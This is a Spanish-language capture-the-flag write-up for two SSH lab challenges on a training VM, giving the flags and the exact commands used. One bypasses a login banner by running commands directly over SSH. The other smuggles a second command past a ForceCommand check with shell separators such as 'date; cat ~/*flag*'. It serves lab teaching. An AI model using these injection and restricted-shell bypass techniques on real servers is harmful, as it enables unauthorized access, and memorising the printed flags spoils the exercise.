# F2 - Into the Box

En GitHub, cada bloque tiene un botón de copiar arriba a la derecha.
En la terminal de Kali pegá con **Ctrl+Shift+V** y apretá Enter.

> Esta categoría no está en el repo de referencia (NicoDeGiacomo/SEGINF-CHALLENGES) — se arma
> acá a medida que la resolvemos en vivo. Todo necesita la VM levantada (`10.168.192.7`).
>
> 📍 **Todo esto corre en Kali** salvo que se indique lo contrario.

---

## 1. Unauthorized

**Flag: `seclab{you m4y SurPrISE hOw M4NY TIMEs 7hi5 7rIvI4L TrICK W0rKs}`**

📍 **Kali, en `~/Descargas`.** La clave que da seclab se llama `alice_ecdsa` pero el contenido
es en realidad `ssh-ed25519` (el nombre del archivo no importa, `ssh` detecta el tipo solo).

```bash
chmod 0600 alice_ecdsa
ssh -p 2331 -i alice_ecdsa alice@10.168.192.7
```

Al conectar tira un banner de "Unauthorized" y corta la conexión (`Connection to ... closed`)
antes de darte una shell. Ese cartel+exit suele estar en un script que solo corre al abrir una
shell **interactiva** de login (tipo `.bash_profile`/`.bashrc` con un `exit` al final) — no en el
login en sí. Pedile a SSH que ejecute un comando directo en vez de una shell interactiva, y ese
script ni se llega a correr:

```bash
ssh -p 2331 -i alice_ecdsa alice@10.168.192.7 "whoami && ls -la ~"
```

```bash
ssh -p 2331 -i alice_ecdsa alice@10.168.192.7 "cat ~/*flag* 2>/dev/null"
```

> Si el `Connection refused` aparece antes de llegar al banner, es que el scenario de seclab no
> está "running" todavía — hay que iniciarlo desde la página (no alcanza con tener el passcode).

---

## 2. The Force be with You

**Flag: `seclab{tHis IS 4 Pr3mI3r Of a command injection, mOre CHaLLENGes Ar3 c0MiNg}`**

📍 **Kali, en `~/Descargas`.** `eve` configuró su SSH del lado del server con `ForceCommand`
apuntando a un script propio: cualquier comando que mandes por SSH se ignora y en su lugar corre
ese script, que solo deja pasar si le pedís exactamente `date`. La idea es que el script valida
el comando con algo tipo `[[ $SSH_ORIGINAL_COMMAND == date* ]]` y después lo ejecuta tal cual
(sin sanitizar) — si el comando empieza con `date` pero tiene un separador de shell después
(`;`, `&&`, `|`), el script lo deja pasar y el segundo comando también se ejecuta:

```bash
chmod 0600 eve_ecdsa
ssh -p 2331 -i eve_ecdsa eve@10.168.192.7 "date; ls -la ~"
```

Con eso viendo el home, sacar el flag:

```bash
ssh -p 2331 -i eve_ecdsa eve@10.168.192.7 "date; cat ~/*flag* 2>/dev/null"
```

> Si `date; ...` no cuela, probar otros separadores de shell en el mismo lugar: `date && ...`,
> `date | ...`, o con substitución de comando tipo `` date `cat ~/flag` ``/`date $(cat ~/flag)`.
